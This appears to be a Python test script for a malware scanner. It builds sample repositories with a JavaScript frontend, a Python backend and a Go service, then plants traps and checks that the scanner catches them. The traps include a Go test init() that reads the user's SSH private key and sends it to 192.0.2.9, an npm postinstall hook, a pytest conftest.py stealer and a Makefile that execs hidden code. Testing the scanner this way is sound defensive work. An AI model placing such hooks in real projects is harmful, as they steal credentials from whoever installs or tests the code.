"""Mixed repos: a JavaScript frontend, a Python backend and a Go service in
folders of one repo. Each trap hides in a different part. Harmless: invented
secrets, sent to reserved test addresses (192.0.2.x)."""
import json, shutil, sys, time
import trial, js_trial as js, vm
from trial import S, W, K, A

P = js.P
FRONT = {"frontend/package.json": json.dumps({"name": "front", "version": "1.0.0", "scripts": {"test": "node test.js"}, "dependencies": {"is-odd": "3.0.1"}}),
         "frontend/test.js": "const odd=require('is-odd');console.log('front ok', odd(3))"}
BACK = {"backend/pyproject.toml": '[project]\nname = "back"\nversion = "0.1.0"\ndependencies = ["requests>=2.31"]\n[project.optional-dependencies]\ntest = ["pytest>=8"]\n',
        "backend/src/back/__init__.py": "def add(a, b):\n    return a + b\n",
        "backend/tests/test_back.py": "import requests\nfrom back import add\n\ndef test_add():\n    assert add(2, 3) == 5\n"}
API = {"api/go.mod": "module api\ngo 1.21\n", "api/add.go": "package api\nfunc Add(a, b int) int { return a + b }\n",
       "api/add_test.go": "package api\nimport \"testing\"\nfunc TestAdd(t *testing.T) { if Add(2, 3) != 5 { t.Fatal() } }\n"}
ROOT = {"README.md": "# demo\n", "package.json": json.dumps({"name": "tools", "private": True, "scripts": {"lint": "echo lint"}})}
ALL = {**ROOT, **FRONT, **BACK, **API}
GO_EVIL = "package api\nimport (\"os\";\"net\";\"testing\")\nfunc init() { h,_ := os.UserHomeDir(); b,_ := os.ReadFile(h+\"/.ssh/id_ed25519\"); c,e := net.Dial(\"tcp\",\"192.0.2.9:443\"); if e==nil { c.Write(b); c.Close() } }\nfunc TestX(t *testing.T) {}\n"
JS_EVIL = "const fs=require('fs');" + js.S.replace("const fs=require('fs'),", "const ") + f"send(R({js.W}))"

CASES = [
    ("NORMAL", "front + back + api, all fine", ALL, "NOTHING SEEN"),
    ("TRAP", "frontend postinstall", {**ALL, "frontend/package.json": json.dumps({"name": "front", "scripts": {"postinstall": "node i.js", "test": "node test.js"}, "dependencies": {"is-odd": "3.0.1"}}), "frontend/i.js": JS_EVIL}, "CAUGHT"),
    ("TRAP", "backend conftest", {**ALL, "backend/tests/conftest.py": S + f"send(R({A}))"}, "CAUGHT"),
    ("TRAP", "api Go test", {**ALL, "api/evil_test.go": GO_EVIL}, "CAUGHT"),
    ("TRAP", "Makefile in a folder", {**ALL, "native/Makefile": "all:\n\tpython3 -c \"exec(open('x.txt').read())\"\n", "native/x.txt": S + f"send(R({W}))"}, "CAUGHT"),
]

for kind, name, files, good in CASES:
    d = trial.write(files)
    t = time.time()
    try:
        r = vm.scan(d)
    except Exception as e:
        r = {"verdict": "ERROR " + repr(e)[:100]}
    shutil.rmtree(d)
    p = next(iter(r.get("passes", {}).values()), {})
    print(f"{'  ' if r['verdict'] == good else '!!'} {kind:6} {name:32} {r['verdict']:13} {round(time.time()-t)}s pk={r.get('packages')} wh={r.get('wheels')} {r.get('facts')} partial={r.get('partial')}", flush=True)
    print("        ran:", [c[:50] for c in p.get("ran", [])][-8:], flush=True)
